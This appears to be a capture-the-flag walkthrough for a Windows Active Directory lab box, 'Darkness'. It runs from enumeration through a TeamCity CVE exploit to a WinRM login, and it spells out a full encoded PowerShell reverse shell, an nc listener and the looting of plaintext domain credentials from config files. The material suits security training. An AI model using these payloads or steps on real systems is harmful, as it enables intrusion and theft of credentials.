# Darkness

## Find Open Ports and Services Running on the Target IP

Command:

```bash
nmap -sC -sV <target_ip> -oA nmap_output
```

The scan identifies the target as **Windows** and reveals a full Active Directory
service spread on a domain controller:

```text
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
80/tcp   open  http          Microsoft IIS httpd 10.0
|_http-title: Did not follow redirect to http://darkness.htb/
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: DARKNESS.HTB)
445/tcp  open  microsoft-ds
464/tcp  open  kpasswd5
593/tcp  open  ncacn_http
636/tcp  open  ssl/ldap
3268/tcp open  ldap
3269/tcp open  ssl/ldap
Service Info: Host: DC01; OS: Windows
```

Observations:

- `53` DNS, `88` Kerberos, `389/636/3268/3269` LDAP, `445` SMB — a full AD stack; the host is **DC01** in **DARKNESS.HTB**.
- `80/tcp` is **IIS 10.0** redirecting to `http://darkness.htb/`.
- The SSL certificate SANs confirm `DC01.DARKNESS.HTB`, `DARKNESS.HTB`, `DARKNESS`.

Add the names to `/etc/hosts`:

```bash
echo "<target_ip>  darkness.htb DC01.darkness.htb DC01" | sudo tee -a /etc/hosts
```

---

## Investigate the Web Service

Open `http://darkness.htb/` in a browser. It is a single static marketing page —
"Darkness Security", a Bootstrap one-pager with a `sales@darkness.htb` contact and no
login, no upload, no forms.

```bash
whatweb http://darkness.htb/
curl -s http://darkness.htb/ | sed 's/<[^>]*>//g' | grep -viE '^\s*$'
```

Reading the body copy turns up a human name in a testimonial — **Lauren Dustiness,
Founder & CEO.** Directory and vhost brute-forcing come back empty:

```bash
ffuf -k -u http://darkness.htb/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt -e .aspx,.asp,.html -ac
ffuf -u http://darkness.htb/ -H "Host: FUZZ.darkness.htb" -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-20000.txt -ac
```

Only `index.html` exists, and every unknown vhost collapses to an identical `302`. The
site is a **decoy** — the real content is not reachable by guessing. It has to be read
out of Active Directory itself.

---

## Enumerate AD DNS over Anonymous LDAP

Anonymous LDAP against the main naming context is locked down (it returns only
referrals), but the **AD-integrated DNS partition** (`DomainDnsZones`) allows an
anonymous read of its `dnsNode` objects:

```bash
ldapsearch -x -H ldap://<target_ip> -b "DC=DomainDnsZones,DC=darkness,DC=htb" "(objectClass=dnsNode)" dc name
```

Among the standard SRV / `_msdcs` records, a non-default host record appears:

```text
dc: dc01
dc: devops-portal
```

**`devops-portal`** is the hidden vhost the decoy site was hiding. Add it and probe it:

```bash
echo "<target_ip>  devops-portal.darkness.htb" | sudo tee -a /etc/hosts
whatweb http://devops-portal.darkness.htb/
```

```text
HTTP/1.1 401
WWW-Authenticate: Basic realm="TeamCity"
TeamCity-Node-Id: MAIN_SERVER
X-Powered-By: ARR/3.0
```

It is a **JetBrains TeamCity** server, reverse-proxied by IIS Application Request
Routing (ARR).

---

## Fingerprint TeamCity and Exploit CVE-2026-63077

Read the version from the login page:

```bash
curl -s http://devops-portal.darkness.htb/login.html | grep -ioE 'Version [0-9.]+ \(build [0-9]+\)'
```

```text
Version 2026.1.2 (build 222647)
```

TeamCity **2026.1.2** is vulnerable to **CVE-2026-63077** — a critical, pre-auth remote
code execution flaw in the agent-polling protocol (XStream deserialization), fixed in
2026.1.3 / 2025.11.7. The agent endpoint is plain HTTP and proxies through ARR on port
80, so the reverse proxy is the delivery path.

Using the public proof-of-concept for CVE-2026-63077
([sfewer-r7/CVE-2026-63077](https://github.com/sfewer-r7/CVE-2026-63077/blob/main/CVE-2026-63077.py)),
the shell is delivered through the PoC's `--cmd` option with a reverse-shell payload,
caught on a local listener. Fill in the three commands you used:

```bash
# 1) Start a listener on the attacking host (your chosen port)
nc -lvnp 8888

# 2) Reverse-shell payload to pass via --cmd
LHOST=$(ip -4 addr show tun0 | grep -oP '(?<=inet\s)\d+(\.\d+){3}')
PS='$c=New-Object System.Net.Sockets.TCPClient("'"$LHOST"'",8888);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$r2=$r+"PS "+(pwd).Path+"> ";$sb=([text.encoding]::ASCII).GetBytes($r2);$s.Write($sb,0,$sb.Length);$s.Flush()};$c.Close()'
B64=$(echo -n "$PS" | iconv -t UTF-16LE | base64 -w0)
echo "powershell -nop -w hidden -enc $B64"

# 3) Run the PoC against the TeamCity endpoint, passing the payload to --cmd
python3 exploit.py --cmd "powershell -nop -w hidden -enc $B64" http://devops-portal.darkness.htb/
```

The callback lands a shell as the TeamCity service account:

```text
whoami
darkness\svc_teamcity
```

> The exploit runs in the context of the TeamCity server process — here, the domain
> service account `DARKNESS\svc_teamcity`. Note your attacking IP (LHOST / `tun0`) for
> the payload in step 2.

---

## Loot Domain Credentials from the TeamCity Config

As `svc_teamcity`, mine the TeamCity project configuration on disk. The build
configurations under the *PlatformEngineering* project store a deploy credential as a
plaintext environment variable:

```powershell
Select-String -Path C:\ProgramData\JetBrains\TeamCity\config\projects\PlatformEngineering\buildTypes\*.xml -Pattern 'DEPLOY_CREDS|DARKNESS\\'
```

```text
<param name="env.DEPLOY_CREDS" value="DARKNESS\l.dustiness:k7m3np9qx2vw" spec="text" />
```

Domain credentials: **`l.dustiness : k7m3np9qx2vw`**. The build-config chat logs also
disclose the wider employee roster (`m.ashford`, `k.sato`, `c.fortuna`, `a.fontaine`)
and confirm the `f.lastname` naming scheme.

---

## Log In over WinRM as l.dustiness

Validate the credential and confirm WinRM access:

```bash
nxc smb   <target_ip> -u l.dustiness -p 'k7m3np9qx2vw'
nxc winrm <target_ip> -u l.dustiness -p 'k7m3np9qx2vw'
```

```text
WINRM  ... [+] DARKNESS.HTB\l.dustiness:k7m3np9qx2vw (Pwn3d!)
```

`l.dustiness` is a member of **Remote Management Users**, so drop into an interactive
shell:

```bash
evil-winrm -i <target_ip> -u l.dustiness -p 'k7m3np9qx2vw'
```

---

## Retrieve User Flag

```cmd
type C:\Users\l.dustiness\Desktop\user.txt
```

The user flag is obtained.

---